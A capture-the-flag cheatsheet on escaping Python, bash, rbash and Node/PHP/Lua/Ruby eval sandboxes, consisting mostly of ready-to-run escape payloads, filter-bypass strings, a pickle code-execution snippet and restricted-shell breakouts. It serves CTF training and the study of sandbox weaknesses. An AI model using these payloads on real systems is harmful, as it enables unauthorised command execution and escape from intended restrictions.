---
title: Jail escapes (Python pyjail, bash jail, rbash/restricted shells, eval sandboxes)
category: misc
tags: [jail, pyjail, python-sandbox, eval, exec, builtins, __subclasses__, __globals__, breakpoint, pdb, help, nfkc, unicode-bypass, decorators, walrus, audit-hook, bash-jail, rbash, restricted-shell, wildcard, glob, ifs, brace-expansion, ansi-c-quoting, $0, vim-escape, less-escape, ssh-noprofile, node-vm, lua-sandbox, gtfobins]
sources: [https://shirajuki.js.org/blog/pyjail-cheatsheet/, https://jia.je/ctf-writeups/misc/pyjail.html, https://github.com/jailctf, https://book.hacktricks.xyz/linux-hardening/bypass-bash-restrictions, https://ctftime.org/writeup/23450, https://ctftime.org/writeup/36580, https://gtfobins.github.io/, https://github.com/zernanvash/cheatsheet]
---
# Jail escapes

A jail is a service (usually `nc host port`) that evaluates your input after filtering it. Step 1 is always to read the filter (blacklist of characters/words, length limit, removed builtins, audit hooks) and the version (Python 3.x minor version changes `__subclasses__` indices). Goal: read `flag.txt` or get `sh`.

## Python jail recon and the classic one-liners
**When you see:** `eval(input())`, `exec(code, {'__builtins__': {}})`, a banner listing banned words, a Python prompt over netcat.
**Try:** in order, the shortest that passes the filter:
```python
__import__('os').system('sh')
__import__('os').system('cat flag*')
open('flag.txt').read()
print(open('/flag').read())
breakpoint()                       # pdb prompt -> import os; os.system('sh')
help()                             # then type a topic like 'os' -> pager less -> !sh
exec(input())                      # bypass length/char filter: send real payload on next line
eval(input())
[x for x in ().__class__.__base__.__subclasses__() if x.__name__=='Popen'][0](['sh'])
```
Recon payloads: `print(dir())`, `print(globals())`, `print(__builtins__)`, `import sys; print(sys.version)`.
**Pitfalls:** `eval` accepts only expressions (no `import`, no `=`); use `__import__` and walrus `:=`. Output may not be echoed - use `print` or raise an exception containing the data (`int(open('flag').read())` leaks via the ValueError text).
**Sources:** https://shirajuki.js.org/blog/pyjail-cheatsheet/ , https://jia.je/ctf-writeups/misc/pyjail.html

## Getting builtins back when __builtins__ is removed
**When you see:** `{'__builtins__': None}` or `{}` passed as globals; `NameError: name 'open' is not defined`.
**Try:** walk the object graph from a literal.
```python
().__class__.__base__.__subclasses__()                      # list every class; find one with useful __init__.__globals__
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='_wrap_close'][0].__init__.__globals__['system']('sh')
[c for c in ().__class__.__mro__[1].__subclasses__() if 'BuiltinImporter' in c.__name__][0].load_module('os').system('sh')
print.__self__                                              # builtins module (if print survives)
(_ for _ in ()).gi_frame.f_builtins                         # generator frame builtins
help.__call__.__builtins__
''.__class__.__mro__[1].__subclasses__()[N].__init__.__globals__['__builtins__']['__import__']('os')
```
Find the index offline in the same Python version: `for i,c in enumerate(().__class__.__base__.__subclasses__()): print(i,c)`.
**Pitfalls:** indices differ per Python version and loaded modules; always search by `__name__` rather than hard-coding numbers.
**Sources:** https://shirajuki.js.org/blog/pyjail-cheatsheet/ , https://github.com/jailctf

## Character / keyword filter bypasses (quotes, parentheses, underscores, letters)
**When you see:** banned characters like `'"`, `()`, `_`, `.`, ASCII letters, or words like `import`, `os`, `system`, `flag`.
**Try:**
```python
# build strings without quotes
chr(111)+chr(115)                       # 'os'
f"{111:c}{115:c}"                        # 'os' (needs quotes for f-string; use when only some quotes banned)
bytes([102,108,97,103]).decode()        # 'flag'
().__doc__[19]                          # slice letters out of docstrings
# keyword splitting
getattr(__import__('o'+'s'),'sys'+'tem')('sh')
__import__('o''s')                     # implicit concatenation
# no parentheses: decorators call functions
@exec
@input
def a():pass                            # exec(input(...)) without writing ( ) yourself (multi-line input needed)
# no letters: Python normalizes identifiers with NFKC, so mathematical/italic Unicode letters work
𝘣𝘳𝘦𝘢𝘬𝘱𝘰𝘪𝘯𝘵()                           # == breakpoint()
𝐞𝐱𝐞𝐜(𝐢𝐧𝐩𝐮𝐭())
# no underscores: walrus / getattr with constructed names
getattr(getattr((),chr(95)*2+'class'+chr(95)*2),chr(95)*2+'base'+chr(95)*2)
# file read helpers
license._Printer__filenames=['/flag.txt']; license()
```
**Pitfalls:** NFKC applies to identifiers only, not to string literal contents. Decorator trick needs the jail to `exec` multi-line input. Check whether the filter runs before or after `.lower()`/normalization.
**Sources:** https://shirajuki.js.org/blog/pyjail-cheatsheet/ , https://jia.je/ctf-writeups/misc/pyjail.html

## Audit hooks, length limits, and other Python sandboxes
**When you see:** `sys.addaudithook(...)` blocking `os.system`/`open`; `len(code) < 20`; `ast` checks forbidding Call/Attribute nodes.
**Try:** audit-hook-free primitives (`_posixsubprocess.fork_exec`, `gc` object reuse, signal/frame tricks); for length limits stage the payload: `exec(input())` (17 chars) or `eval(input())`; for AST checks, use decorators, class definitions with metaclasses, or `__getattr__` on a class you define. For `pickle.loads` on input: craft a pickle with `__reduce__` returning `(os.system, ('sh',))`.
```python
import pickle, os, base64
class P:
    def __reduce__(self): return (os.system, ('cat flag.txt',))
print(base64.b64encode(pickle.dumps(P())))
```
**Pitfalls:** audit hooks cannot be removed from Python code, but they only see specific events - find an action that triggers none. The jailctf "pyjail-collection" repo is a good offline practice set.
**Sources:** https://github.com/jailctf , https://shirajuki.js.org/blog/pyjail-cheatsheet/

## Bash jail: filtered characters and words
**When you see:** a shell wrapper that blocks words (`cat`, `flag`, `bash`), spaces, slashes, or letters; prints "Bad character".
**Try:**
```bash
c''at fl''ag.txt ; c\at fl\ag.txt ; "c"at flag.txt     # break keyword matching
cat${IFS}flag.txt ; cat$IFS$9flag.txt ; {cat,flag.txt}  # no spaces
cat<flag.txt                                             # no spaces, redirection
/???/??t /???/????.???                                   # globs: /bin/cat /xxx/flag.txt (match by length)
/bin/c?t f*
${PATH:0:1}                                              # '/' without typing a slash
$'\x63\x61\x74' $'\x66\x6c\x61\x67\x2e\x74\x78\x74'      # ANSI-C quoting hex
$(printf '\143\141\164') flag.txt                        # octal
echo $(<flag.txt) ; while read l; do echo "$l"; done < flag.txt   # read without cat (builtins only)
. ./flag.txt                                             # sourcing prints "command not found: <flag text>" on stderr
$0                                                       # if the jail runs via sh -c, $0 may be a fresh shell
${SHELL}                                                 # spawn the user's shell
```
No letters at all: use only `$`, `_`, `?`, `.`, `/`, digits and globs, e.g. `$_` (last argument), `/???/???` globs, and `$'\101'` octal escapes if `'` and `\` are allowed.
**Pitfalls:** test globs locally because `/???/??t` may match several binaries (the first match runs with the others as arguments). `$IFS` may be filtered; `$9` (empty) and `${IFS%??}` are alternatives.
**Sources:** https://book.hacktricks.xyz/linux-hardening/bypass-bash-restrictions , https://ctftime.org/writeup/23450

## rbash / restricted shell / menu shell escape
**When you see:** SSH login lands in `rbash` (`echo $SHELL` -> /bin/rbash), `cd: restricted`, `/` not allowed in commands, or a menu application instead of a shell.
**Try:**
```bash
ssh user@host -t "bash --noprofile"        # run a different command before rbash loads profile
ssh user@host -t "/bin/sh"
ssh user@host 'cat flag.txt'
echo $PATH; ls $PATH; compgen -c            # what can I run?
vi  ->  :set shell=/bin/bash  :shell        # vim/vi escape; also :!sh
less file -> !sh ; man ls -> !sh ; more -> !sh
awk 'BEGIN{system("/bin/sh")}'
find . -exec /bin/sh \; -quit
python3 -c 'import os; os.system("/bin/sh")'
BASH_CMDS[x]=/bin/sh; x                     # rbash hash-table trick
export -p                                    # check if PATH/SHELL are read-only
scp/sftp to upload or download files when shell is restricted
```
Menu apps: look for options that open an editor/pager (less, vi, nano with ^R^X), "ping" fields vulnerable to `;` injection, or file viewers that accept paths.
**Pitfalls:** if PATH is read-only and only a few binaries are linked in `~/bin`, check each against GTFOBins "Shell" section.
**Sources:** https://ctftime.org/writeup/36580 , https://gtfobins.github.io/ , https://github.com/zernanvash/cheatsheet (Restricted Shell Escape blueprint)

## Other eval sandboxes: Node.js vm, PHP, Lua, Ruby, SQL-like
**When you see:** "calculator" services that eval math, Node `vm.runInNewContext`, PHP `eval`/`preg_replace /e`, Lua `load`, Ruby `instance_eval`.
**Try:**
```javascript
// Node vm escape (vm is not a security boundary)
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat flag.txt').toString()
```
```php
system('cat flag.txt'); // or with filtered letters: ('sys'.'tem')('ls'); ${'_GET'}[0]($_GET[1]);
```
```lua
os.execute('sh')  -- or io.open('flag.txt'):read('*a')
```
```ruby
`cat flag.txt`   # or system('sh'), IO.read('flag.txt')
```
Math-only evaluators: try `__import__`, `1;id`, `$(id)`, and template syntax `{{7*7}}` to detect the engine.
**Pitfalls:** Node `vm2` has known CVEs; check the version string. Output may need `toString()` or `JSON.stringify`.
**Sources:** https://book.hacktricks.xyz/linux-hardening/bypass-bash-restrictions , https://shirajuki.js.org/blog/pyjail-cheatsheet/
